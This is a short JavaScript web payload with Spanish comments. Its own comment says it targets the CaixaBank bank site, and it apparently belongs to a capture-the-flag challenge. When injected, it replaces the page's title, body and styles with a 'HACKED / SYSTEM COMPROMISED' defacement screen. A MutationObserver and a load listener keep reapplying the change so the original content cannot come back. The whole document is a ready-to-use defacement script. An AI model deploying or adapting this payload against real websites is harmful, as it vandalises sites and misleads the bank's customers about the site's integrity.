// Payload para modificar el contenido del sitio CaixaBank
(function() {
    // Función para modificar todo el contenido
    function hackSite() {
        // Cambiar el título
        document.title = "HACKED BY HTB CHALLENGER";
        
        // Modificar el body completo
        document.body.innerHTML = `
            <div style="background-color: #000; color: #0f0; height: 100vh; display: flex; justify-content: center; align-items: center; flex-direction: column; font-family: monospace;">
                <h1 style="font-size: 72px; margin: 0; text-shadow: 0 0 20px #0f0;">SYSTEM COMPROMISED</h1>
                <p style="font-size: 24px; margin: 20px 0;">This site has been taken over</p>
                <p style="font-size: 18px;">HTB Challenge Completed</p>
                <pre style="color: #0f0; font-size: 14px; margin-top: 40px;">
 _   _            _            _ 
| | | | __ _  ___| | _____  __| |
| |_| |/ _\` |/ __| |/ / _ \\/ _\` |
|  _  | (_| | (__|   <  __/ (_| |
|_| |_|\__,_|\___|_|\_\___|\__,_|
                </pre>
            </div>
        `;
        
        // Modificar todos los estilos
        document.head.innerHTML = `
            <style>
                * { margin: 0; padding: 0; box-sizing: border-box; }
                body { overflow: hidden; }
            </style>
        `;
    }
    
    // Ejecutar inmediatamente
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', hackSite);
    } else {
        hackSite();
    }
    
    // Prevenir que se recargue el contenido original
    window.addEventListener('load', hackSite);
    
    // Interceptar cualquier intento de modificar el DOM
    const observer = new MutationObserver(function(mutations) {
        hackSite();
    });
    
    observer.observe(document.body, {
        childList: true,
        subtree: true
    });
})();